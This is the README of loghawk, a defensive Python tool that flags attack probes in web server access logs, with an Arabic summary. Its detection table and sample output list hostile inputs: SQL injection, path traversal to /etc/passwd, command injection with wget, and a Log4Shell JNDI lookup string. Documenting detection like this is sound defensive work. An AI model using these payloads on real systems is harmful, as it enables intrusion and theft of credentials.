# loghawk

[![CI](https://github.com/Amr-Sherif-11/loghawk/actions/workflows/ci.yml/badge.svg)](https://github.com/Amr-Sherif-11/loghawk/actions/workflows/ci.yml)
[![release](https://img.shields.io/github/v/release/Amr-Sherif-11/loghawk)](https://github.com/Amr-Sherif-11/loghawk/releases)
[![license](https://img.shields.io/badge/license-MIT-blue.svg)](LICENSE)
[![python](https://img.shields.io/badge/python-3.8%2B-blue.svg)](https://www.python.org/)

Attack-probe analyzer for Apache and Nginx access logs. One Python file, no
dependencies, reads plain or gzipped logs, and turns thousands of lines into a
short list of who tried what.

Design notes, measured results and known limits: [WRITEUP.md](WRITEUP.md).

## The problem

Small servers and shared hosting keep an access log that nobody reads. When a
site is probed, the evidence is already in that log: requests for `/.env` and
`/.git/config`, `UNION SELECT` inside a query string, a user agent called
`sqlmap`, 27 requests for admin paths that do not exist in 30 seconds. Reading
that by hand does not happen in practice, so the attack goes unnoticed.

`loghawk` reads the log and answers three questions: which IPs behaved like
attackers, what did each one try, and how bad does it look.

## What it detects

| Category | What it looks for |
| --- | --- |
| `sqli` | UNION SELECT, quote-or-1=1, information_schema, SLEEP(), xp_cmdshell |
| `traversal` | `../`, `%2e%2e`, `/etc/passwd`, `/proc/self/environ`, null bytes |
| `xss` | `<script`, `onerror=`, `javascript:`, `<svg`, `<img src` |
| `cmdi` | `;cat`, `|wget`, `$(...)`, `|| cmd` |
| `file-inclusion` | `=http://`, `=php://`, `=file://`, `=data:` in a parameter |
| `log4shell` | `${jndi:` |
| `shellshock` | `() { :; };` |
| `sensitive-path` | `.env`, `.git/`, `.aws/`, `wp-config.php`, `phpmyadmin`, `backup`, `actuator/env`, and similar |
| `scanner` | sqlmap, nikto, nuclei, nmap, masscan, gobuster, wpscan, ffuf, hydra and friends in the user agent |
| `brute-force` | 8 or more 401/403 responses on one path from one IP |
| `enumeration` | 25 or more 404 responses from one IP |

That is eight request-pattern rules, one user-agent rule, and two behavioural
rules counted from response codes.

Formats: Apache/Nginx combined and common, `.gz` files, stdin, and JSON lines
(Caddy, Traefik, `nginx-log-json` style).

## Install

Python 3.8 or newer, standard library only:

```bash
git clone https://github.com/Amr-Sherif-11/loghawk.git
cd loghawk
python3 loghawk.py --help
```

## Usage

```bash
# a normal log
python3 loghawk.py /var/log/nginx/access.log

# rotated log, with event detail and a shorter table
python3 loghawk.py /var/log/nginx/access.log.1.gz --details --top 5

# through a pipe
zcat access.log.gz | python3 loghawk.py -

# machine readable, for a dashboard or a ticket
python3 loghawk.py access.log --json > report.json

# only the noisy sources
python3 loghawk.py access.log --min-score 50
```

| Option | Meaning |
| --- | --- |
| `--format auto\|combined\|json` | log format, `auto` detects JSON lines |
| `--json` | full report as JSON |
| `--details` | print each matched request (first 200; `--json` has all) |
| `--top N` | rows in the source table (default 10) |
| `--min-score N` | hide sources below this risk score |
| `--brute-threshold N` | auth failures on one path before it counts as brute force (default 8) |
| `--enum-threshold N` | 404s before it counts as enumeration (default 25) |

Exit code is `0` for a completed analysis, whether or not the log contained
attacks. Read the report, not the exit code.

## Example run

Real output of `python3 loghawk.py sample_access.log --top 8` on 2026-12-28. The
included sample log has 62 lines of synthetic traffic (documentation IP ranges
from RFC 5737, no real host):

```text
loghawk 1.0.0 - 62 lines parsed
window: 2026-12-23T02:00:37+02:00 .. 2026-12-23T02:11:05+02:00

49 suspicious events from 5 source(s)

CATEGORY        EVENTS
scanner             33
sensitive-path       5
sqli                 3
traversal            2
log4shell            1
cmdi                 1
xss                  1
file-inclusion       1
brute-force          1
enumeration          1

SCORE  SOURCE IP        EVENTS   REQS  CATEGORIES
  100  198.51.100.99        28     27  enumeration, scanner
  100  192.0.2.55           12      6  scanner, sensitive-path, traversal
  100  203.0.113.9           5      5  cmdi, file-inclusion, log4shell, traversal, xss
  100  203.0.113.7           3      4  sqli
   30  198.51.100.77         1     10  brute-force
```

All 62 lines parsed, none skipped. The output matches the committed
`sample-output.txt`, which CI checks with `diff` on every push.

With `--details` you get the requests themselves:

```text
EVENT DETAIL
  2026-12-23T02:06:21+02:00 203.0.113.7     sqli            /ar/services?q=1+UNION+SELECT+username,password+FROM+users  [500]
  2026-12-23T02:06:31+02:00 192.0.2.55      traversal       /../../../../etc/passwd  [400]
  2026-12-23T02:06:46+02:00 203.0.113.9     log4shell       /login?next=${jndi:ldap://203.0.113.9:1389/a}  [400]
```

## How the score works

Every rule carries a weight: SQL injection 40, Log4Shell 45, Shellshock 45,
traversal 35, command injection 35, file inclusion 30, XSS 25, sensitive path
20, scanner user agent 30, and the behavioural rules 30 for brute force and 20
for enumeration.

A source IP's score is the sum of the weights of every request that matched,
capped at 100. That means repeated hits from one rule add up: the sample's
`203.0.113.7` made three SQL injection probes, 3 x 40 = 120, which is reported
as 100. The cap keeps one noisy scanner from dwarfing a source that did one
serious thing, at the cost of losing the difference between "one probe" and
"thirty probes" in the score itself; the `EVENTS` column keeps that difference
visible.

## Tuning

The thresholds are flags because a shop with a busy login page has different
normal traffic from a brochure site. The rule tables `PATH_RULES` and `UA_RULES`
near the top of the file are plain data: (id, weight, description, compiled
pattern). Lower a weight to make a rule matter less, or delete its line to drop
it. Adding a rule is four lines.

## Limits

`loghawk` is a log reader, not a WAF or an IDS. It matches patterns, so a search
for the words "union select" in a documentation site is a false positive
(measured: `/docs?q=union+select+explained` is reported as `sqli`), and an
attacker who encodes differently can slip past a rule. It does not read POST
bodies (they are not in the log), it has no GeoIP, and it does not block
anything. Event counts are per request, not per rule, so a scanner that makes 33
requests shows 33 events. Lines that fail to parse are counted in the header and
otherwise ignored. `--min-score` filters the source table only; the JSON
`events` array still contains every event. What it gives you is a fast, honest
first pass over evidence you already have.

## Tests

```bash
python3 -m unittest discover -p 'test_*.py'
```

15 unit tests cover log parsing, each rule, and the behavioural thresholds. The
suite is offline and takes milliseconds. GitHub Actions runs it on Python 3.8
through 3.13 on every push and pull request, then diffs the sample run against
`sample-output.txt`.

## Authorized use

Use it on logs from servers you own or are responsible for defending.

## License

MIT, see `LICENSE`.

---

## بالعربي

**المشكلة:** السيرفرات الصغيرة والاستضافة المشتركة بتسيب ملف اللوج (access log) من غير ما حد يفتحه. ولما حد يجرب يخترق الموقع، الأثر بيكون موجود في اللوج نفسه: طلبات لـ `/.env` و `/.git/config`، أو `UNION SELECT` جوه الرابط، أو user agent اسمه `sqlmap`، أو عشرات الطلبات لمسارات إدارة مش موجودة. محدش بيقرا آلاف السطور بإيده، فالمحاولة بتعدي من غير ما حد ياخد باله.

الأداة بتقرا اللوج وترد على تلات أسئلة: مين الـ IP اللي اتصرف كأنه بيهجم، جرب إيه، وقد إيه الموضوع خطير.

**بتكشف إيه:** حقن SQL، الـ path traversal، XSS، حقن أوامر، تضمين ملفات، Log4Shell، Shellshock، محاولات الوصول لملفات حساسة، سكانر معروف من الـ user agent، ومحاولات brute force و تخمين مسارات. يعني تمن قواعد على الطلب نفسه، وقاعدة على الـ user agent، وقاعدتين سلوكيتين بيتحسبوا من أكواد الرد.

**التشغيل:** بايثون 3.8 أو أحدث، من غير أي مكتبات خارجية.

```bash
python3 loghawk.py /var/log/nginx/access.log
python3 loghawk.py access.log.1.gz --details
zcat access.log.gz | python3 loghawk.py -
python3 loghawk.py access.log --json > report.json
```

**المخرج:** جدول بعدد المحاولات لكل نوع، وجدول تاني لأخطر الـ IPs بدرجة خطورة من 100، ولو حبيت `--details` بيوريك كل طلب اتطابق (أول 200 طلب، والـ `--json` فيه الكل).

**طريقة الحساب:** كل قاعدة ليها وزن (حقن SQL 40، Log4Shell 45، Shellshock 45، traversal 35، حقن أوامر 35، تضمين ملفات 30، XSS 25، مسار حساس 20، سكانر 30، brute force 30، تخمين مسارات 20). درجة الـ IP هي مجموع أوزان كل طلب اتطابق، بحد أقصى 100. يعني تكرار نفس القاعدة بيتراكم: في اللوج النموذجي الـ IP عمل تلات محاولات حقن SQL، 3 × 40 = 120، وبيتسجل 100.

**الحدود:** الأداة قارئ لوج، مش WAF ولا IDS. بتشتغل بالمطابقة، فممكن يحصل إنذار كاذب لو صفحة توثيق فيها كلمة `union select` (متقاس: `/docs?q=union+select+explained` بيتسجل `sqli`)، ومهاجم بترميز مختلف ممكن يعدي. مش بتقرا جسم طلبات POST، ومفيش GeoIP، ومش بتمنع أي حاجة. وعدد الأحداث بيتحسب لكل طلب مش لكل قاعدة، والسطور اللي مش بتتفهم بتتعد في الهيدر وبس.

**الاختبارات:** 15 اختبار وحدة، من غير إنترنت، وبتشتغل على بايثون 3.8 لحد 3.13 في GitHub Actions مع كل push.

**الاستخدام المصرح:** على سيرفراتك أو سيرفرات مسؤول عن حمايتها فقط.

**الترخيص:** MIT.
